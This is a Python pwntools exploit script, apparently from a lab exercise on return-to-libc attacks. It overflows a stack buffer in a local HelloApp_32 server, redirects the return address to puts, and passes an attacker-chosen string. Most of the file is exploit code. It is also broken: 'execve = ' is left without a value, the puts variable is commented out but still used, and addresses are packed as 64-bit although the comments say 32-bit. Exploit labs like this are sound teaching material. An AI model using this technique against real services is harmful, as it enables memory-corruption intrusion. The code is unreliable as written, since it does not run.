#!/usr/bin/python3
import os
import socket
import sys
import struct
import time
from pwn import *

# /bin/nc localhost <>

# TODO use objdump or GDB to find the address of the puts function
# Then insert that address here in integer format
# https://www.man7.org/linux/man-pages/man3/puts.3.html
#puts=0xf7e07d40 # Puts can be found using print puts in gdb
execve = 

# TODO use GDB to find the address of the buffer we're overflowing
# Then insert that address here in integer format
target_buf=0xffffcd3e

# TODO dissassemble the HelloApp_32 code to figure out the offset
# of the return address relative to the beginning of the target buffer
# Then insert that offset here in integer format
ret_addr_offset=0xfe
# buffer offset from rbp -0xfa
# rbp offset from return address -0x4
# Total offset 0xfe

# TODO this is the address our return-to-libc call should return to
# Use 0x0 to let the server crash after puts finished
orig_return_addr=0x0

if len(sys.argv) < 2:
    print("Syntax: %s <port num>" % __file__)
    exit(-1)

# Set up a simple TCP connection to the server
sock = remote("127.0.0.1", int(sys.argv[1]))

# Wait for the server to send us the greeting
print("got " + sock.recv(1024).decode("utf-8"))

# Construct the payload
#                                                                                                                  ┌> target_buf
#                                    ┌> used as first arg in puts         |<-----------ret_addr_offset------------>|
# Stack: <HIGH ADDRESSES>            |                     ...|==retaddr==|spilled_rbp|===========buffer===========| <LOW ADDRESSES>  (stack grow direction -->)
# Required payload:      string|ptr_to_string|orig_return_addr|new_retaddr|qqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqq|                                                                   
#                          ^-points to-'        puts <--0x8049246-points to--'
ptr_to_string = target_buf+ret_addr_offset+4+4+4
string = b"HELP_IVE_BEEN_BACKDOORED!"
payload = b"q" * (ret_addr_offset) # Padding
payload += struct.pack("<Q", puts) # Address of puts, 32-bit little endian
payload += struct.pack("<Q", orig_return_addr)
# Address of the string argument we want to pass to puts
payload += struct.pack("<Q", ptr_to_string) 
payload += string # Could also be put inside buffer
payload += b"\n"

# Send the payload
sock.send(payload)

# Print the response (should be the string printed by puts on the victim end)
sys.stdout.buffer.write(sock.recv())
sys.stdout.buffer.write(sock.recv())

sock.interactive()